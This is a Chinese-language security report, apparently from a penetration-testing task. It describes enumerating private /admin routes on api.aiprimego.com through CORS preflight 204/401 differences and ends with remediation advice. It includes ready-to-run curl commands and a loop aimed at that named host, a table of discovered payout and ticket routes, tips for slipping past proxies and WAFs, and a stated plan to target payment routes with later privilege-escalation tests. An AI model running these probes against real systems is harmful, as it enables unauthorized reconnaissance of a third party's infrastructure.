# aiprimego api.aiprimego.com：OPTIONS 预检 204/401 二态枚举私有 /admin 路由族

## 1. 原理与前置

- 目标为 Medusa/Mercur 风格路由器：CORS 预检处理器在鉴权中间件**之前**按「路径 + Access-Control-Request-Method」查路由表。
- 命中路由 → 直接 204 空体短路；未命中 → 落到鉴权中间件 → 401。
- **前置**：零账号、零 Cookie、零 Authorization；目标 API 边缘公网可达。
- **必须 `curl -sk --noproxy '*'` 直连**（本机/平台代理会改写 CORS 头与响应体，是最常见假阴性）。
- 串行 ≥1.5s，避免触发边缘限速。

## 2. 校准对（决定本法是否成立）

```bash
API=https://api.aiprimego.com; O='Origin: https://aiprimego.com'
curl -sk -X OPTIONS -H "$O" -H 'Access-Control-Request-Method: GET'  -o /dev/null -w '%{http_code}\n' "$API/admin/orders"  # 204
curl -sk -X OPTIONS -H "$O" -H 'Access-Control-Request-Method: POST' -o /dev/null -w '%{http_code}\n' "$API/admin/orders"  # 401
```

判据：**同路径换方法即 204→401**，说明 204 是「方法维度的路由命中」，不是全站兜底。
若两条都 204，说明预检在路由前无条件短路，本法作废（改用带会话的 404/401 三态对照）。
若两条都 401，说明目标未开 CORS 预检或该前缀整体被边缘拦，本法作废。

## 3. 逐条枚举

```bash
for p in /admin/digital-codes /admin/affiliates /admin/affiliate-commissions \
         /admin/affiliate-payouts /admin/seller-payouts /admin/support/tickets; do
  printf '%-40s %s\n' "$p" \
    "$(curl -sk -X OPTIONS -H "$O" -H 'Access-Control-Request-Method: GET' -o /dev/null -w '%{http_code}' "$API$p")"
done
```

子路由需按其真实方法再打一发（`:id/pay`、`:id/reject`、`:messages` 均为 POST）。

## 4. 实测结果（task#184，2026-11-10）

| 路径 | 方法 | OPTIONS |
|---|---|---|
| /admin/orders | GET | 204（校准） |
| /admin/orders | POST | 401（校准） |
| /admin/digital-codes | GET / POST | 204 |
| /admin/affiliates | GET | 204 |
| /admin/affiliate-commissions | GET | 204 |
| /admin/affiliate-payouts | GET；/:id/pay POST；/:id/reject POST | 204 |
| /admin/seller-payouts | GET；/balances GET；/:id/pay POST；/:id/reject POST | 204 |
| /admin/support/tickets | GET；/:id GET；/:id/messages POST | 204 |
| 随机路径 / 不支持方法 | — | 401 / 26B |

匿名可见的唯一后台配置：`GET /admin/feature-flags` → 200 / 214B，`rbac=false`、`seller_registration=true`。

## 5. 判据与边界

- **204** = 该「路径 + 方法」在路由表中存在；**401/26B** = 不存在（或方法不匹配）。
- 该法只泄露**路由存在性与方法签名**，不泄露参数、不返回业务数据。
- 边界（如实标注）：本轮全部正常方法请求 `/admin/*` 均为 401/26B（md5 `6beba43f7511…`），畸形 JSON 为 400/105B（md5 `c3a09ba9e0ab…`），**未取得任何匿名业务响应**，因此按「路由存在性泄露（info-expose）」定级，不声称越权。
- 拿到路由清单的价值：为后续带凭据/低权账号的越权验证提供精确目标（发卡、代付、工单读写在资金链上优先级最高）。

## 6. 常见失败原因

| 现象 | 原因 |
|---|---|
| 全路径都 204 | 预检在路由前无条件短路，或前置 CDN 统一回 204；改用带会话三态对照 |
| 全路径都 401 | 目标未开 CORS 预检 / 边缘把 OPTIONS 拦掉；换 `Origin` 为主站或 API 自身域 |
| 全路径 403/000 | 走了本机代理或被 WAF 拦；`--noproxy '*'` + 桌面 UA 重试 |
| 204 与 200 混出 | 该前缀存在非预检的 GET 处理器（如 /admin/feature-flags），注意区分 |

## 7. 修复建议

CORS 预检应在路由解析前统一返回固定响应（不区分路径命中与否），或对未认证预检直接 401/403；路由表不应成为可枚举面。同时收紧 `/admin/feature-flags` 的匿名可读性。